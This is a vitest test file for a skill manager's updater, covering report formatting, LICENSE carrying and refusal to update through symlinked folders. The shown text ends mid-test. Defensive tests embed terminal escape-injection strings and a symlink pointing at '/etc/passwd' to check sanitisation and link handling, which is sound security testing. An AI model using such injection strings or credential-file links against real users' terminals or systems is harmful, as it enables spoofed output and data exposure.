import { describe, test, expect, beforeEach, afterEach, vi } from "vitest";
import {
  access,
  chmod,
  mkdtemp,
  writeFile,
  mkdir,
  rm,
  readFile,
  readdir,
  readlink,
  realpath,
  symlink,
} from "fs/promises";
import { execFileSync } from "child_process";
import { existsSync } from "fs";
import { tmpdir } from "os";
import { join } from "path";
import { isPathInside } from "./utils/fs";
import {
  shortHash,
  resolveSourceType,
  sourceToCloneUrl,
  extractOwnerRepo,
  getLatestRemoteCommit,
  formatOutdatedTable,
  formatOutdatedJSON,
  formatLibraryOutdated,
  formatOutdatedMachine,
  formatUpdateJSON,
  formatUpdateMachine,
  updateSkills,
  updateSkill,
  rollbackSkill,
  checkOutdated,
} from "./updater";
import type {
  OutdatedSummary,
  UpdateSummary,
  _RollbackTestOverrides,
  _UpdateTestOverrides,
} from "./updater";
import type { LockEntry } from "./utils/types";
import { snapshotTree } from "./utils/test-tree-snapshot";
import {
  git,
  HOOKS_PATH_FORMS,
  makeHookRepo,
  writeGlobalGitConfig,
} from "./utils/test-git-hooks";

// ─── shortHash ──────────────────────────────────────────────────────────────

describe("shortHash", () => {
  test("truncates a 40-char hash to 7 chars", () => {
    const hash = "a1b2c3d4e5f6789012345678901234567890abcd";
    expect(shortHash(hash)).toBe("a1b2c3d");
  });

  test("returns 'unknown' for unknown hash", () => {
    expect(shortHash("unknown")).toBe("unknown");
  });

  test("returns 'unknown' for empty string", () => {
    expect(shortHash("")).toBe("unknown");
  });

  test("handles short hashes gracefully", () => {
    expect(shortHash("abc")).toBe("abc");
  });
});

// ─── resolveSourceType ──────────────────────────────────────────────────────

describe("resolveSourceType", () => {
  test("returns explicit sourceType when present", () => {
    const entry: LockEntry = {
      source: "github:user/repo",
      commitHash: "abc1234",
      ref: "main",
      installedAt: "2026-01-01T00:00:00.000Z",
      provider: "claude",
      sourceType: "registry",
    };
    expect(resolveSourceType(entry)).toBe("registry");
  });

  test("infers local from source string", () => {
    const entry: LockEntry = {
      source: "local:/path/to/skill",
      commitHash: "abc1234",
      ref: null,
      installedAt: "2026-01-01T00:00:00.000Z",
      provider: "claude",
    };
    expect(resolveSourceType(entry)).toBe("local");
  });

  test("defaults to github for github: sources", () => {
    const entry: LockEntry = {
      source: "github:user/repo",
      commitHash: "abc1234",
      ref: "main",
      installedAt: "2026-01-01T00:00:00.000Z",
      provider: "claude",
    };
    expect(resolveSourceType(entry)).toBe("github");
  });

  test("defaults to github for unknown formats", () => {
    const entry: LockEntry = {
      source: "something-else",
      commitHash: "abc1234",
      ref: "main",
      installedAt: "2026-01-01T00:00:00.000Z",
      provider: "claude",
    };
    expect(resolveSourceType(entry)).toBe("github");
  });
});

// ─── sourceToCloneUrl ───────────────────────────────────────────────────────

describe("sourceToCloneUrl", () => {
  test("converts github:owner/repo to HTTPS clone URL", () => {
    expect(sourceToCloneUrl("github:alice/my-skill")).toBe(
      "https://github.com/alice/my-skill.git",
    );
  });

  test("returns null for local sources", () => {
    expect(sourceToCloneUrl("local:/path/to/skill")).toBeNull();
  });

  test("returns null for unknown formats", () => {
    expect(sourceToCloneUrl("something-else")).toBeNull();
  });

  test("returns file:// URL as-is", () => {
    expect(sourceToCloneUrl("file:///tmp/my-repo.git")).toBe(
      "file:///tmp/my-repo.git",
    );
  });

  test("strips #ref fragment from github source", () => {
    expect(sourceToCloneUrl("github:alice/my-skill#main")).toBe(
      "https://github.com/alice/my-skill.git",
    );
  });

  test("strips #ref:subpath fragment from github source", () => {
    expect(sourceToCloneUrl("github:alice/my-skill#v2:src/skill")).toBe(
      "https://github.com/alice/my-skill.git",
    );
  });
});

// ─── extractOwnerRepo ─────────────────────────────────────────────────────

describe("extractOwnerRepo", () => {
  test("extracts owner and repo from github:owner/repo", () => {
    const result = extractOwnerRepo("github:alice/my-skill");
    expect(result).toEqual({ owner: "alice", repo: "my-skill" });
  });

  test("strips #ref fragment before extracting", () => {
    const result = extractOwnerRepo("github:alice/my-skill#main");
    expect(result).toEqual({ owner: "alice", repo: "my-skill" });
  });

  test("strips #ref:subpath fragment before extracting", () => {
    const result = extractOwnerRepo("github:alice/my-skill#v2:src/skill");
    expect(result).toEqual({ owner: "alice", repo: "my-skill" });
  });

  test("returns null for non-github sources", () => {
    expect(extractOwnerRepo("local:/path/to/skill")).toBeNull();
    expect(extractOwnerRepo("file:///tmp/repo")).toBeNull();
  });

  test("returns null for malformed github sources", () => {
    expect(extractOwnerRepo("github:")).toBeNull();
    expect(extractOwnerRepo("github:onlyowner")).toBeNull();
  });
});

// ─── formatOutdatedTable ────────────────────────────────────────────────────

describe("formatOutdatedTable / formatOutdatedJSON deprecation (#907)", () => {
  const ESC = String.fromCharCode(27);
  const summary = (): OutdatedSummary => ({
    entries: [
      {
        name: "old-skill",
        installedCommit: "1234567",
        latestCommit: "1234567",
        source: "github:acme/skills",
        sourceType: "github",
        status: "up-to-date",
        installedVersion: "1.0.0",
        latestVersion: "1.0.0",
        deprecated: true,
        supersededBy: "github:acme/skills:skills/new-skill",
      },
      {
        name: "hostile",
        installedCommit: "1234567",
        latestCommit: "1234567",
        source: "github:acme/skills",
        sourceType: "github",
        status: "up-to-date",
        deprecated: true,
        supersededBy: `github:a/b:c${ESC}[2J`,
      },
      {
        name: "plain",
        installedCommit: "1234567",
        latestCommit: "1234567",
        source: "github:acme/skills",
        sourceType: "github",
        status: "up-to-date",
      },
    ],
    outdatedCount: 0,
    upToDateCount: 3,
    untrackedCount: 0,
    errorCount: 0,
  });

  test("the table shows deprecated → replacement and counts deprecated skills", () => {
    const output = formatOutdatedTable(summary(), false);
    expect(output).toContain(
      "(deprecated → github:acme/skills:skills/new-skill)",
    );
    const hostileLine = output.split("\n").find((l) => l.startsWith("hostile"));
    expect(hostileLine).toContain("(deprecated)");
    expect(output).not.toContain(ESC);
    const plainLine = output.split("\n").find((l) => l.startsWith("plain"));
    expect(plainLine).not.toContain("deprecated");
    expect(output).toContain("3 up to date, 2 deprecated");
  });

  test("JSON carries the fields only on deprecated skills, dropping invalid replacements", () => {
    const data = JSON.parse(formatOutdatedJSON(summary()));
    expect(data.skills[0]).toMatchObject({
      deprecated: true,
      supersededBy: "github:acme/skills:skills/new-skill",
    });
    expect(data.skills[1].deprecated).toBe(true);
    expect(data.skills[1]).not.toHaveProperty("supersededBy");
    expect(data.skills[2]).not.toHaveProperty("deprecated");
    expect(data.skills[2]).not.toHaveProperty("supersededBy");
  });
});

describe("formatOutdatedTable", () => {
  test("shows 'No skills installed' when empty", () => {
    const summary: OutdatedSummary = {
      entries: [],
      outdatedCount: 0,
      upToDateCount: 0,
      untrackedCount: 0,
      errorCount: 0,
    };
    expect(formatOutdatedTable(summary, false)).toBe("No skills installed.");
  });

  test("formats entries with correct status labels", () => {
    const summary: OutdatedSummary = {
      entries: [
        {
          name: "code-review",
          installedCommit: "a1b2c3d",
          latestCommit: "e5f6g7h",
          source: "github:user/repo",
          sourceType: "registry",
          status: "outdated",
        },
        {
          name: "my-skill",
          installedCommit: "1234567",
          latestCommit: "1234567",
          source: "github:user/skill",
          sourceType: "github",
          status: "up-to-date",
        },
        {
          name: "old-skill",
          installedCommit: "unknown",
          latestCommit: "unknown",
          source: "github:user/old",
          sourceType: "github",
          status: "untracked",
        },
      ],
      outdatedCount: 1,
      upToDateCount: 1,
      untrackedCount: 1,
      errorCount: 0,
    };

    const output = formatOutdatedTable(summary, false);
    expect(output).toContain("code-review");
    expect(output).toContain("my-skill");
    expect(output).toContain("old-skill");
    expect(output).toContain("1 outdated");
    expect(output).toContain("1 up to date");
    expect(output).toContain("1 untracked");
  });

  test("includes summary line with all categories", () => {
    const summary: OutdatedSummary = {
      entries: [
        {
          name: "err-skill",
          installedCommit: "abc1234",
          latestCommit: "unknown",
          source: "github:user/err",
          sourceType: "github",
          status: "error",
          error: "Failed to fetch",
        },
      ],
      outdatedCount: 0,
      upToDateCount: 0,
      untrackedCount: 0,
      errorCount: 1,
    };

    const output = formatOutdatedTable(summary, false);
    expect(output).toContain("1 error");
  });
});

describe("outdated output carries no raw control bytes (#830)", () => {
  const hostile = "evil\x1b[31m\x1b]8;;mailto:e@x\x07L\x1b]8;;\x07\u009b\x7f";
  const summary: OutdatedSummary = {
    entries: [
      {
        name: `name-${hostile}`,
        installedCommit: "abc1234",
        latestCommit: "def5678",
        source: `github:user/${hostile}`,
        sourceType: "github",
        status: "error",
        error: `boom ${hostile}`,
      },
    ],
    outdatedCount: 0,
    upToDateCount: 0,
    untrackedCount: 0,
    errorCount: 1,
  };
  // eslint-disable-next-line no-control-regex
  const raw = /[\x00-\x08\x0b-\x1f\x7f-\x9f]/;

  test("the human table strips them", () => {
    const table = formatOutdatedTable(summary, false);
    expect(table).not.toMatch(raw);
    expect(table).toContain("name-evil?[31m");
  });

  test("commits and versions are compared before they are stripped", () => {
    const table = formatOutdatedTable(
      {
        entries: [
          {
            name: "moved",
            installedCommit: "abc\x01",
            latestCommit: "abc\x02",
            source: "github:user/repo",
            sourceType: "github",
            status: "up-to-date",
            installedVersion: "1.0\x01",
            latestVersion: "1.0\x02",
          },
        ],
        outdatedCount: 0,
        upToDateCount: 1,
        untrackedCount: 0,
        errorCount: 0,
      },
      false,
    );
    expect(table).toContain("(up to date, skill folder unchanged)");
    expect(table).toContain("1.0? → 1.0?");
    expect(table).not.toMatch(raw);
  });

  test("the JSON escapes them and decodes to the original strings", () => {
    const json = formatOutdatedJSON(summary);
    expect(json).not.toMatch(raw);
    expect(JSON.parse(json).skills[0].name).toBe(`name-${hostile}`);
  });
});

describe("formatOutdatedTable versions (#807)", () => {
  const base = {
    source: "github:user/repo",
    sourceType: "github" as const,
  };
  const summary: OutdatedSummary = {
    entries: [
      {
        ...base,
        name: "bumped",
        installedCommit: "b9a6981",
        latestCommit: "a8464c5",
        status: "outdated",
        installedVersion: "1.6.0",
        latestVersion: "1.7.0",
      },
      {
        ...base,
        name: "same-version",
        installedCommit: "b9a6981",
        latestCommit: "a8464c5",
        status: "outdated",
        installedVersion: "1.3.0",
        latestVersion: "1.3.0",
      },
      {
        ...base,
        name: "untouched",
        installedCommit: "b9a6981",
        latestCommit: "a8464c5",
        status: "up-to-date",
        installedVersion: "2.0.0",
        latestVersion: "2.0.0",
      },
      {
        ...base,
        name: "no-version",
        installedCommit: "b9a6981",
        latestCommit: "a8464c5",
        status: "outdated",
        installedVersion: null,
        latestVersion: null,
      },
      {
        name: "local-one",
        installedCommit: "abc1234",
        latestCommit: "abc1234",
        source: "local:/x",
        sourceType: "local",
        status: "up-to-date",
      },
    ],
    outdatedCount: 3,
    upToDateCount: 2,
    untrackedCount: 0,
    errorCount: 0,
  };

  test("shows installed → latest versions and marks untouched folders", () => {
    const lines = formatOutdatedTable(summary, false).split("\n");
    expect(lines[0]).toContain("Version");
    const row = (name: string) => lines.find((l) => l.startsWith(name)) ?? "";
    expect(row("bumped")).toContain("1.6.0 → 1.7.0");
    expect(row("same-version")).toContain("1.3.0 → 1.3.0");
    expect(row("untouched")).toContain("2.0.0");
    expect(row("untouched")).not.toContain("→");
    expect(row("untouched")).toContain("(up to date, skill folder unchanged)");
    expect(row("no-version")).toMatch(/a8464c5\s+-\s+github/);
    expect(row("local-one")).toContain("(up to date)");
    expect(row("local-one")).not.toContain("skill folder unchanged");
  });

  test("widens the name column for names longer than 22 characters", () => {
    const long: OutdatedSummary = {
      ...summary,
      entries: [{ ...summary.entries[0], name: "appstore-review-checker" }],
    };
    const lines = formatOutdatedTable(long, false).split("\n");
    expect(lines[2]).toMatch(/^appstore-review-checker {2}b9a6981/);
    expect(lines[0].indexOf("Installed")).toBe(lines[2].indexOf("b9a6981"));
  });

  test("shows inspection failures without --verbose, statuses unchanged", () => {
    const failed: OutdatedSummary = {
      ...summary,
      entries: [
        { ...summary.entries[0], inspectionError: "fetch failed: boom" },
        { ...summary.entries[3], inspectionError: "fetch failed: boom" },
        summary.entries[2],
      ],
    };
    const table = formatOutdatedTable(failed, false);
    expect(table.split("\n").at(-1)).toBe(
      "2 skills not fully checked against their folder (see --json inspectionError)",
    );
    expect(formatOutdatedTable(summary, false)).not.toContain(
      "not fully checked",
    );
    const parsed = JSON.parse(formatOutdatedJSON(failed));
    expect(parsed.skills[0]).toMatchObject({
      status: "outdated",
      inspectionError: "fetch failed: boom",
    });
    expect(parsed.skills[2]).not.toHaveProperty("inspectionError");
  });

  test("JSON adds versions to GitHub entries only and keeps existing fields", () => {
    const parsed = JSON.parse(formatOutdatedJSON(summary));
    expect(parsed.skills[0]).toEqual({
      name: "bumped",
      installed: "b9a6981",
      latest: "a8464c5",
      source: "github",
      status: "outdated",
      installedVersion: "1.6.0",
      latestVersion: "1.7.0",
    });
    expect(parsed.skills[2].status).toBe("up-to-date");
    expect(parsed.skills[3].installedVersion).toBeNull();
    expect(parsed.skills[3].latestVersion).toBeNull();
    expect(parsed.skills[4]).not.toHaveProperty("installedVersion");
    expect(parsed.skills[4]).not.toHaveProperty("latestVersion");
  });
});

// ─── formatOutdatedJSON ─────────────────────────────────────────────────────

describe("formatOutdatedJSON", () => {
  test("produces valid JSON with correct structure", () => {
    const summary: OutdatedSummary = {
      entries: [
        {
          name: "test-skill",
          installedCommit: "a1b2c3d",
          latestCommit: "e5f6g7h",
          source: "github:user/repo",
          sourceType: "github",
          status: "outdated",
        },
      ],
      outdatedCount: 1,
      upToDateCount: 0,
      untrackedCount: 0,
      errorCount: 0,
    };

    const parsed = JSON.parse(formatOutdatedJSON(summary));
    expect(parsed.skills).toHaveLength(1);
    expect(parsed.skills[0].name).toBe("test-skill");
    expect(parsed.skills[0].status).toBe("outdated");
    expect(parsed.summary.outdated).toBe(1);
    // Always present, empty without library skills (#1117).
    expect(parsed.librarySkills).toEqual([]);
    expect(parsed.librarySummary.outdated).toBe(0);
    expect(parsed).not.toHaveProperty("libraryError");
  });
});

describe("formatLibraryOutdated (#1117)", () => {
  test("is empty without library skills and marks each row otherwise", () => {
    const empty: OutdatedSummary = {
      entries: [],
      outdatedCount: 0,
      upToDateCount: 0,
      untrackedCount: 0,
      errorCount: 0,
    };
    expect(formatLibraryOutdated(empty, false)).toBe("");
    const text = formatLibraryOutdated(
      {
        ...empty,
        entries: [
          {
            name: "a",
            installedCommit: "a1b2c3d",
            latestCommit: "e5f6a7b",
            source: "github:user/repo",
            sourceType: "github",
            status: "outdated",
            pinned: true,
          },
        ],
        outdatedCount: 1,
      },
      false,
    );
    expect(text).toMatch(/^a .*library github$/m);
    expect(text).toContain("asm library update --all");
    expect(text).toMatch(/^Pinned to a commit.*: a\./m);
  });
});

// ─── formatOutdatedMachine ──────────────────────────────────────────────────

describe("formatOutdatedMachine", () => {
  test("produces v1 envelope format", () => {
    const summary: OutdatedSummary = {
      entries: [],
      outdatedCount: 0,
      upToDateCount: 0,
      untrackedCount: 0,
      errorCount: 0,
    };

    const parsed = JSON.parse(formatOutdatedMachine(summary));
    expect(parsed.v).toBe(1);
    expect(parsed.type).toBe("outdated");
    expect(parsed.data).toBeDefined();
    expect(parsed.data.skills).toEqual(expect.any(Array));
  });
});

// ─── formatUpdateJSON ───────────────────────────────────────────────────────

describe("formatUpdateJSON", () => {
  test("produces valid JSON with correct structure", () => {
    const summary: UpdateSummary = {
      results: [
        {
          name: "my-skill",
          status: "updated",
          oldCommit: "a1b2c3d",
          newCommit: "e5f6g7h",
          securityVerdict: "safe",
          warning: "The old copy is left",
        },
        {
          name: "bad-skill",
          status: "skipped",
          reason: "Security audit: dangerous",
          securityVerdict: "dangerous",
        },
      ],
      updatedCount: 1,
      skippedCount: 1,
      failedCount: 0,
    };

    const parsed = JSON.parse(formatUpdateJSON(summary));
    expect(parsed.results[0].warning).toBe("The old copy is left");
    expect(parsed.results).toHaveLength(2);
    expect(parsed.results[0].status).toBe("updated");
    expect(parsed.results[1].status).toBe("skipped");
    expect(parsed.summary.updated).toBe(1);
    expect(parsed.summary.skipped).toBe(1);
    expect(parsed.results[0]).not.toHaveProperty("licenseCarried");
  });

  test("names a carried LICENSE (#1014)", () => {
    const parsed = JSON.parse(
      formatUpdateJSON({
        results: [
          {
            name: "my-skill",
            status: "updated",
            licenseCarried: { file: "LICENSE", from: "LICENSE" },
          },
        ],
        updatedCount: 1,
        skippedCount: 0,
        failedCount: 0,
      }),
    );
    expect(parsed.results[0].licenseCarried).toEqual({
      file: "LICENSE",
      from: "LICENSE",
    });
  });

  test("names a licence asm eval credits that was not carried, and why (#1014)", () => {
    const refused = {
      file: "LICENSE",
      from: "LICENSE",
      reason: "over-size-limit" as const,
    };
    const parsed = JSON.parse(
      formatUpdateJSON({
        results: [
          { name: "my-skill", status: "updated", licenseNotCarried: refused },
        ],
        updatedCount: 1,
        skippedCount: 0,
        failedCount: 0,
      }),
    );
    expect(parsed.results[0].licenseNotCarried).toEqual(refused);
    expect(parsed.results[0]).not.toHaveProperty("licenseCarried");
  });

  test("names the links left out of the copy (#1019)", () => {
    const linksDropped = [{ path: "LICENSE", target: "/etc/passwd" }];
    const parsed = JSON.parse(
      formatUpdateJSON({
        results: [{ name: "my-skill", status: "updated", linksDropped }],
        updatedCount: 1,
        skippedCount: 0,
        failedCount: 0,
      }),
    );
    expect(parsed.results[0].linksDropped).toEqual(linksDropped);
    expect(
      JSON.parse(
        formatUpdateJSON({
          results: [{ name: "my-skill", status: "updated" }],
          updatedCount: 1,
          skippedCount: 0,
          failedCount: 0,
        }),
      ).results[0],
    ).not.toHaveProperty("linksDropped");
  });
});

// ─── updateSkill carries the source repo LICENSE (#1014) ────────────────────

describe("updateSkill carries the source repo LICENSE (#1014)", () => {
  let base: string;
  let work: string;
  let bare: string;
  let skillsDir: string;

  const commitAll = (msg: string) => {
    git(["add", "-A"], work);
    git(
      ["-c", "user.name=t", "-c", "user.email=t@t", "commit", "-qm", msg],
      work,
    );
    git(["push", "-q", bare, "HEAD:refs/heads/main"], work);
    return git(["rev-parse", "HEAD"], work);
  };

  beforeEach(async () => {
    base = await realpath(await mkdtemp(join(tmpdir(), "asm-1014-update-")));
    work = join(base, "work");
    bare = join(base, "remote.git");
    skillsDir = join(base, "installed");
    await mkdir(join(work, "skills", "demo"), { recursive: true });
    git(["init", "-q", "-b", "main", work]);
    git(["init", "-q", "--bare", "-b", "main", bare]);
  });

  afterEach(async () => {
    await rm(base, { recursive: true, force: true });
  });

  const update = (entry: LockEntry) =>
    updateSkill("demo", entry, true, {
      auditFn: async () => ({ verdict: "safe" }),
      loadConfigFn: async () =>
        ({ providers: [{ name: "claude", global: skillsDir }] }) as any,
      resolveProviderPathFn: (p: string) => p,
      writeLockEntryFn: async () => {},
    });

  const entryAt = (commitHash: string): LockEntry => ({
    source: `file://${bare}`,
    commitHash,
    ref: null,
    installedAt: "2026-01-01T00:00:00.000Z",
    provider: "claude",
    sourceType: "github",
    skillPath: "skills/demo",
  });

  test("an update brings the changed root LICENSE into the installed skill", async () => {
    await writeFile(join(work, "LICENSE"), "MIT License\nCopyright 2025 A\n");
    await writeFile(join(work, "skills", "demo", "SKILL.md"), "v1\n");
    const first = commitAll("v1");
    // Installed copy of v1, with the v1 root LICENSE carried in.
    await mkdir(join(skillsDir, "demo"), { recursive: true });
    await writeFile(join(skillsDir, "demo", "SKILL.md"), "v1\n");
    await writeFile(
      join(skillsDir, "demo", "LICENSE"),
      "MIT License\nCopyright 2025 A\n",
    );

    const V2_LICENSE = Buffer.from("MIT License\r\nCopyright 2026 B\r\n\xff");
    await writeFile(join(work, "LICENSE"), V2_LICENSE);
    await writeFile(join(work, "skills", "demo", "SKILL.md"), "v2\n");
    commitAll("v2");

    const result = await update(entryAt(first));
    expect(result.status).toBe("updated");
    expect(result.licenseCarried).toEqual({ file: "LICENSE", from: "LICENSE" });
    expect(await readFile(join(skillsDir, "demo", "SKILL.md"), "utf-8")).toBe(
      "v2\n",
    );
    expect(await readFile(join(skillsDir, "demo", "LICENSE"))).toEqual(
      V2_LICENSE,
    );
  });

  test("an update reads the licence while the clone is still a git checkout", async () => {
    // No skills folder: only the clone's .git bounds eval's search.
    await mkdir(join(work, "demo"), { recursive: true });
    await writeFile(join(work, "LICENSE"), "MIT\n");
    await writeFile(join(work, "demo", "SKILL.md"), "v1\n");
    const first = commitAll("v1");
    await writeFile(join(work, "demo", "SKILL.md"), "v2\n");
    commitAll("v2");
    const result = await update({ ...entryAt(first), skillPath: "demo" });
    expect(result.status).toBe("updated");
    expect(result.licenseCarried).toEqual({ file: "LICENSE", from: "LICENSE" });
    expect(await readFile(join(skillsDir, "demo", "LICENSE"), "utf-8")).toBe(
      "MIT\n",
    );
  });

  test("an update into a fresh target carries the root LICENSE too", async () => {
    await writeFile(join(work, "LICENSE"), "MIT\n");
    await writeFile(join(work, "skills", "demo", "SKILL.md"), "v1\n");
    const first = commitAll("v1");
    await writeFile(join(work, "skills", "demo", "SKILL.md"), "v2\n");
    commitAll("v2");

    const result = await update(entryAt(first));
    expect(result.status).toBe("updated");
    expect(result.licenseCarried).toEqual({ file: "LICENSE", from: "LICENSE" });
    expect(await readFile(join(skillsDir, "demo", "LICENSE"), "utf-8")).toBe(
      "MIT\n",
    );
  });

  test("an update whose skill ships its own LICENSE keeps it", async () => {
    await writeFile(join(work, "LICENSE"), "root\n");
    await writeFile(join(work, "skills", "demo", "SKILL.md"), "v1\n");
    const first = commitAll("v1");
    await writeFile(join(work, "skills", "demo", "LICENSE.md"), "own\n");
    await writeFile(join(work, "skills", "demo", "SKILL.md"), "v2\n");
    commitAll("v2");
    await mkdir(join(skillsDir, "demo"), { recursive: true });
    await writeFile(join(skillsDir, "demo", "SKILL.md"), "v1\n");
    await writeFile(join(skillsDir, "demo", "LICENSE"), "root\n");

    const result = await update(entryAt(first));
    expect(result.status).toBe("updated");
    expect(result.licenseCarried).toBeUndefined();
    expect(
      (await readdir(join(skillsDir, "demo"))).filter((n) =>
        /^license/i.test(n),
      ),
    ).toEqual(["LICENSE.md"]);
  });

  test("an update whose repo dropped its LICENSE leaves none behind", async () => {
    await writeFile(join(work, "LICENSE"), "MIT\n");
    await writeFile(join(work, "skills", "demo", "SKILL.md"), "v1\n");
    const first = commitAll("v1");
    await rm(join(work, "LICENSE"));
    await writeFile(join(work, "skills", "demo", "SKILL.md"), "v2\n");
    commitAll("v2");
    await mkdir(join(skillsDir, "demo"), { recursive: true });
    await writeFile(join(skillsDir, "demo", "SKILL.md"), "v1\n");
    await writeFile(join(skillsDir, "demo", "LICENSE"), "MIT\n");

    const result = await update(entryAt(first));
    expect(result.status).toBe("updated");
    expect(result.licenseCarried).toBeUndefined();
    expect(existsSync(join(skillsDir, "demo", "LICENSE"))).toBe(false);
  });
});

// ─── update / rollback never act through a link (#1019) ─────────────────────

describe.skipIf(process.platform === "win32")(
  "updateSkill and rollbackSkill never act through a link into a checkout (#1019)",
  () => {
    let base: string;
    let work: string;
    let bare: string;
    let first: string;
    let second: string;

    const commitAll = (msg: string) => {
      git(["add", "-A"], work);
      git(
        ["-c", "user.name=t", "-c", "user.email=t@t", "commit", "-qm", msg],
        work,
      );
      git(["push", "-q", bare, "HEAD:refs/heads/main"], work);
      return git(["rev-parse", "HEAD"], work);
    };

    beforeEach(async () => {
      base = await realpath(await mkdtemp(join(tmpdir(), "asm-1019-update-")));
      work = join(base, "work");
      bare = join(base, "remote.git");
      await mkdir(join(work, "skills", "demo"), { recursive: true });
      git(["init", "-q", "-b", "main", work]);
      git(["init", "-q", "--bare", "-b", "main", bare]);
      await writeFile(join(work, "skills", "demo", "SKILL.md"), "v1\n");
      first = commitAll("v1");
      await writeFile(join(work, "skills", "demo", "SKILL.md"), "v2\n");
      second = commitAll("v2");
    });

    afterEach(async () => {
      await rm(base, { recursive: true, force: true });
    });

    const entryAt = (commitHash: string, previous?: string): LockEntry => ({
      source: `file://${bare}`,
      commitHash,
      ...(previous ? { previousCommitHash: previous } : {}),
      ref: null,
      installedAt: "2026-01-01T00:00:00.000Z",
      provider: "claude",
      sourceType: "github",
      skillPath: "skills/demo",
    });

    const overrides = (skillsDir: string, lockEntry?: LockEntry) => ({
      auditFn: async () => ({ verdict: "safe" as const }),
      loadConfigFn: async () =>
        ({ providers: [{ name: "claude", global: skillsDir }] }) as any,
      resolveProviderPathFn: (p: string) => p,
      writeLockEntryFn: async () => {},
      readLockFn: async () =>
        ({ version: 1, skills: lockEntry ? { demo: lockEntry } : {} }) as any,
    });

    /** A git checkout whose root is a skill, as a linked skill folder installs it. */
    async function checkout(): Promise<string> {
      const dir = join(base, "checkout");
      await mkdir(join(dir, ".git", "objects", "ab"), { recursive: true });
      await writeFile(join(dir, ".git", "HEAD"), "ref: refs/heads/main\n");
      await writeFile(join(dir, ".git", "objects", "ab", "cdef"), "obj\n");
      await writeFile(join(dir, "SKILL.md"), "v1\n");
      await writeFile(join(dir, "notes.md"), "uncommitted\n");
      return dir;
    }

    test("W3: update and rollback of an install that is a link to a checkout leave the checkout untouched", async () => {
      const dir = await checkout();
      const skillsDir = join(base, "installed");
      await mkdir(skillsDir);
      const before = await snapshotTree(dir);

      await symlink(dir, join(skillsDir, "demo"));
      const updated = await updateSkill(
        "demo",
        entryAt(first),
        true,
        overrides(skillsDir),
      );
      expect(updated.status).toBe("updated");
      expect(await snapshotTree(dir)).toEqual(before);
      expect(await readFile(join(skillsDir, "demo", "SKILL.md"), "utf-8")).toBe(
        "v2\n",
      );

      await rm(join(skillsDir, "demo"), { recursive: true });
      await symlink(dir, join(skillsDir, "demo"));
      const rolled = await rollbackSkill(
        "demo",
        true,
        overrides(skillsDir, entryAt(second, first)),
      );
      expect(rolled.status).toBe("updated");
      expect(await snapshotTree(dir)).toEqual(before);
      expect(await readFile(join(skillsDir, "demo", "SKILL.md"), "utf-8")).toBe(
        "v1\n",
      );
    });

    test("W4: update and rollback through a provider folder linked into a checkout refuse the real folder there and touch nothing (#1024)", async () => {
      // provider -> repo/skills, as `.claude/skills -> ../skills`: the
      // demo folder there is the user's own, whatever the lock says.
      const repo = join(base, "repo");
      await mkdir(join(repo, ".git", "objects"), { recursive: true });
      await writeFile(join(repo, ".git", "HEAD"), "ref: refs/heads/main\n");
      await mkdir(join(repo, "skills", "other"), { recursive: true });
      await writeFile(join(repo, "skills", "other", "SKILL.md"), "other\n");
      await mkdir(join(repo, "skills", "demo"));
      await writeFile(join(repo, "skills", "demo", "SKILL.md"), "v1\n");
      const provider = join(base, "provider");
      await symlink(join(repo, "skills"), provider);
      const before = await snapshotTree(repo);
      const refused = new RegExp(
        `is reached through the linked folder ${provider} -> .*really lives at ${join(repo, "skills", "demo")}\\..*asm does not replace folders reached through a link.*Nothing was removed or copied`,
        "s",
      );

      const updated = await updateSkill(
        "demo",
        entryAt(first),
        true,
        overrides(provider),
      );
      expect(updated.status).toBe("failed");
      expect(updated.reason).toMatch(refused);
      expect(await snapshotTree(repo)).toEqual(before);

      const rolled = await rollbackSkill(
        "demo",
        true,
        overrides(provider, entryAt(second, first)),
      );
      expect(rolled.status).toBe("failed");
      expect(rolled.reason).toMatch(refused);
      expect(await snapshotTree(repo)).toEqual(before);
    });

    test("W4: an update through a linked provider folder with nothing at the target installs fresh, as before (#1024)", async () => {
      const repo = join(base, "repo");
      await mkdir(join(repo, "skills", "other"), { recursive: true });
      await writeFile(join(repo, "skills", "other", "SKILL.md"), "other\n");
      const provider = join(base, "provider");
      await symlink(join(repo, "skills"), provider);
      const updated = await updateSkill(
        "demo",
        entryAt(first),
        true,
        overrides(provider),
      );
      expect(updated.status).toBe("updated");
      expect(
        await readFile(join(repo, "skills", "demo", "SKILL.md"), "utf-8"),
      ).toBe("v2\n");
      expect(
        await readFile(join(repo, "skills", "other", "SKILL.md"), "utf-8"),
      ).toBe("other\n");
    });

    // The entry's scope decides whether a link holding the current folder
    // counts (`linkedAncestorOf`): a project entry skips it, a global one
    // never does. getcwd() resolves links on POSIX, so the logical current
    // folder a Windows junction keeps is stubbed.
    test("W4 scope: a project entry under a current folder reached through a link updates, as before (#1024)", async () => {
      const realProj = join(base, "realproj");
      await mkdir(join(realProj, "skills", "demo"), { recursive: true });
      await writeFile(join(realProj, "skills", "demo", "SKILL.md"), "v1\n");
      const viaLink = join(base, "L");
      await symlink(realProj, viaLink);
      const cwd = vi.spyOn(process, "cwd").mockReturnValue(viaLink);
      try {
        const updated = await updateSkill(
          "demo",
          { ...entryAt(first), scope: "project" },
          true,
          {
            ...overrides(join(base, "unused")),
            loadConfigFn: async () =>
              ({
                providers: [
                  {
                    name: "claude",
                    global: join(base, "unused"),
                    project: join(viaLink, "skills"),
                  },
                ],
              }) as any,
          },
        );
        expect(updated.status).toBe("updated");
      } finally {
        cwd.mockRestore();
      }
      expect(
        await readFile(join(realProj, "skills", "demo", "SKILL.md"), "utf-8"),
      ).toBe("v2\n");
    });

    test("W4 scope: a global entry is refused even when the current folder is the linked provider folder (#1024)", async () => {
      const repo = join(base, "repo");
      await mkdir(join(repo, "skills", "demo"), { recursive: true });
      await writeFile(join(repo, "skills", "demo", "SKILL.md"), "v1\n");
      const provider = join(base, "provider");
      await symlink(join(repo, "skills"), provider);
      const before = await snapshotTree(repo);
      const cwd = vi.spyOn(process, "cwd").mockReturnValue(provider);
      try {
        const updated = await updateSkill(
          "demo",
          entryAt(first),
          true,
          overrides(provider),
        );
        expect(updated.status).toBe("failed");
        expect(updated.reason).toContain(
          "asm does not replace folders reached through a link",
        );
      } finally {
        cwd.mockRestore();
      }
      expect(await snapshotTree(repo)).toEqual(before);
    });

    test("an update whose target is the incoming copy itself is refused before anything moves (review NIT 1)", async () => {
      // The provider folder is made, while the audit runs, a link to the
      // clone's skills folder: the target then is the update's own source.
      const provider = join(base, "provider");
      let cloneSkill = "";
      const result = await updateSkill("demo", entryAt(first), true, {
        ...overrides(provider),
        auditFn: async (skillPath: string) => {
